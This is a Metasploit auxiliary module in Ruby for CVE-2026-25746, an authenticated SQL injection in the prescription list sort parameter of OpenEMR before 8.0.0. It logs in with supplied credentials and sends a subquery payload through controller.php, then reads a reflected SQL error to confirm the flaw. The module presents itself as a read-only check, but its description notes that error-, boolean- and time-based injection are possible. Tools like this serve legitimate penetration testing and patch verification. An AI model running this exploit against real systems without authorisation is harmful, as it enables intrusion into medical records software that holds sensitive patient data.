class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Authenticated SQL Injection in Prescription List sort',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in OpenEMR prior to 8.0.0.
          C_Prescription::list_action (Prescription::prescriptions_factory)
          concatenates the GET 'sort' parameter into an ORDER BY clause without
          sanitization, reachable at
          /controller.php?prescription=&list=&id=<pid>&sort=<inj>. An
          authenticated user with the patients/rx ACL can inject SQL
          (error/boolean/time based). This module confirms the vulnerability
          read-only via a reflected SQL error referencing an injected
          non-existent table name.
        },
        'Author' => [
          'ChrisSub08', # Original PoC author
          'Rezwanul Haque', # Module author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25746'],
          ['URL', 'https://nvd.nist.gov/vuln/detail/CVE-2026-25746'],
          ['URL', 'https://github.com/ChrisSub08/CVE-2026-25746_SqlInjectionVulnerabilityOpenEMR7.0.4']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptInt.new('PID', [true, 'Patient ID to target for the prescription list', 1])
      ]
    )
  end

  # Marker: injected non-existent table name whose reflected SQL error confirms injection.
  SQLI_MARKER = 'amndr_no_such_tbl_x7'.freeze

  # Merge two Set-Cookie style strings ("k=v; k2=v2") keeping the newest value per key.
  def merge_cookies(current, fresh)
    jar = {}
    [current, fresh].each do |blob|
      next if blob.nil? || blob.empty?

      blob.split(/;\s*/).each do |pair|
        key, value = pair.split('=', 2)
        next if key.nil? || key.strip.empty?

        jar[key.strip] = value.to_s
      end
    end
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response seeding the PHP session (login_screen.php).')
      return nil
    end

    # A session cookie here is nice-to-have; main_screen.php will also issue one
    # on login, so proceed even when login_screen.php does not set one.
    res.get_cookies.to_s
  end

  def authenticate(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login request (main_screen.php).')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ %r{login_screen\.php} || location.include?('error=1') ||
       body =~ %r{login_screen\.php} || body.include?('error=1')
      print_error('Authentication failed: redirected back to the login screen.')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP response during login (code #{res.code}).")
      return nil
    end

    # The PHP session id rotates on successful login -- merge in the fresh cookie.
    cookies = merge_cookies(cookies, res.get_cookies.to_s)

    # Two-phase login (OpenEMR 7.0.3+): fetch the main.php?token_main=... redirect
    # to finalize the authenticated session. Only attempt when present.
    query = parse_location_query(location)
    if query.key?('token_main') || location.include?('main.php')
      finalize = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
        'cookie' => cookies,
        'vars_get' => query
      )

      if finalize
        cookies = merge_cookies(cookies, finalize.get_cookies.to_s)
      end
    end

    cookies
  end

  # Extract the query parameters from a redirect Location so the token_main value is
  # threaded into the finalizing GET to main.php.
  def parse_location_query(location)
    params = {}
    query = location.to_s.split('?', 2)[1]
    return params unless query

    query.split('&').each do |pair|
      key, value = pair.split('=', 2)
      next if key.nil? || key.empty?

      params[key] = value.nil? ? '' : value
    end
    params
  end

  def run
    cookies = seed_session
    return if cookies.nil?

    cookies = authenticate(cookies)
    return if cookies.nil?

    print_status('Authenticated session established; sending SQL injection probe...')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'controller.php'),
      'cookie' => cookies,
      'vars_get' => {
        'prescription' => '',
        'list' => '',
        'id' => datastore['PID'].to_s,
        'sort' => "(SELECT 1 FROM #{SQLI_MARKER})",
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response to the SQL injection probe.')
      return
    end

    body = res.body.to_s

    if body.include?('Site ID is missing') ||
       body =~ %r{login_screen\.php} ||
       body =~ /session\s*timeout/i
      print_error('Request failed: session not valid (login/timeout/site error page returned).')
      return
    end

    unless (body.include?('SQL Statement failed') || body =~ /query failed/i) && body.include?(SQLI_MARKER)
      print_error('Target does not appear vulnerable: expected SQL error marker not reflected.')
      return
    end

    evidence = body[/SQL Statement failed[^\n<]*#{Regexp.escape(SQLI_MARKER)}[^\n<]*/i] ||
               body[/[^\n<]*#{Regexp.escape(SQLI_MARKER)}[^\n<]*/i] ||
               "SQL error reflecting injected table '#{SQLI_MARKER}'"

    print_good("Vulnerable to CVE-2026-25746 (SQLi in prescription list sort): #{evidence.strip}")

    report_vuln(
      host: rhost,
      port: rport,
      name: 'OpenEMR Authenticated SQL Injection (CVE-2026-25746)',
      refs: references,
      info: "Injected table marker '#{SQLI_MARKER}' reflected in SQL error via controller.php sort parameter"
    )
  end
end
